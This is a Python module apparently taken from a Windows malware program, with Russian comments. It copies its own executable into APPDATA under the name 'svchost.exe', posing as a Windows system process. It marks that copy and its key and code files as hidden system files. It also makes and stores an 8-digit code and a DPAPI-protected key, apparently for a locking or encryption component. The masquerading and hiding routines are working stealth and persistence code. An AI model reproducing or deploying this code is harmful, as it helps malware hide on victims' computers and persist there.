# key_store.py
import os
import sys
import hashlib
import secrets
import shutil
import subprocess
import ctypes
from config import APPDATA

KEY_EXE = os.path.join(APPDATA, "svchost.exe")
KEY_DATA = os.path.join(APPDATA, "svchost.dat")
CODE_FILE = os.path.join(APPDATA, "svchost.code")
KEY_LOCK = os.path.join(APPDATA, "svchost.lock")


def _generate_code() -> str:
    return "".join(secrets.choice("0123456789") for _ in range(8))


def _protect(data: bytes) -> bytes:
    """DPAPI-шифрование — только этот пользователь на этом пк может расшифровать"""
    try:
        class DATA_BLOB(ctypes.Structure):
            _fields_ = [("cbData", ctypes.c_ulong),
                        ("pbData", ctypes.POINTER(ctypes.c_char))]
        blob_in = DATA_BLOB(len(data), ctypes.cast(data, ctypes.POINTER(ctypes.c_char)))
        blob_out = DATA_BLOB()
        if ctypes.windll.crypt32.CryptProtectData(
            ctypes.byref(blob_in), None, None, None, None, 0, ctypes.byref(blob_out)
        ):
            out = ctypes.string_at(blob_out.pbData, blob_out.cbData)
            ctypes.windll.kernel32.LocalFree(blob_out.pbData)
            return out
    except Exception:
        pass
    return data


def _unprotect(data: bytes) -> bytes:
    try:
        class DATA_BLOB(ctypes.Structure):
            _fields_ = [("cbData", ctypes.c_ulong),
                        ("pbData", ctypes.POINTER(ctypes.c_char))]
        blob_in = DATA_BLOB(len(data), ctypes.cast(data, ctypes.POINTER(ctypes.c_char)))
        blob_out = DATA_BLOB()
        if ctypes.windll.crypt32.CryptUnprotectData(
            ctypes.byref(blob_in), None, None, None, None, 0, ctypes.byref(blob_out)
        ):
            out = ctypes.string_at(blob_out.pbData, blob_out.cbData)
            ctypes.windll.kernel32.LocalFree(blob_out.pbData)
            return out
    except Exception:
        pass
    return data


def _copy_self():
    try:
        src = sys.executable
        if os.path.abspath(src) != os.path.abspath(KEY_EXE):
            shutil.copy2(src, KEY_EXE)
        subprocess.run(["attrib", "+h", "+s", KEY_EXE],
                       stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    except Exception:
        pass


def ensure_key() -> dict:
    """создаёт svchost.exe + уникальный код + ключ (DPAPI)"""
    os.makedirs(APPDATA, exist_ok=True)

    if os.path.exists(KEY_DATA) and os.path.exists(CODE_FILE) and os.path.exists(KEY_EXE):
        try:
            code = open(CODE_FILE, "r", encoding="utf-8").read().strip()
            enc = open(KEY_DATA, "rb").read()
            key = _unprotect(enc)[:32]
            if code and len(key) == 32:
                return {"code": code, "key": key, "exe": KEY_EXE}
        except Exception:
            pass

    code = _generate_code()
    key = hashlib.sha256(code.encode()).digest()

    _copy_self()

    enc = _protect(key + secrets.token_bytes(32))
    with open(KEY_DATA, "wb") as f:
        f.write(enc)
    subprocess.run(["attrib", "+h", "+s", KEY_DATA],
                   stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

    with open(CODE_FILE, "w", encoding="utf-8") as f:
        f.write(code)
    subprocess.run(["attrib", "+h", "+s", CODE_FILE],
                   stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

    return {"code": code, "key": key, "exe": KEY_EXE}


def get_code() -> str:
    try:
        return open(CODE_FILE, "r", encoding="utf-8").read().strip()
    except Exception:
        return ""


def get_key() -> bytes:
    try:
        enc = open(KEY_DATA, "rb").read()
        k = _unprotect(enc)[:32]
        return k if len(k) == 32 else b""
    except Exception:
        return b""
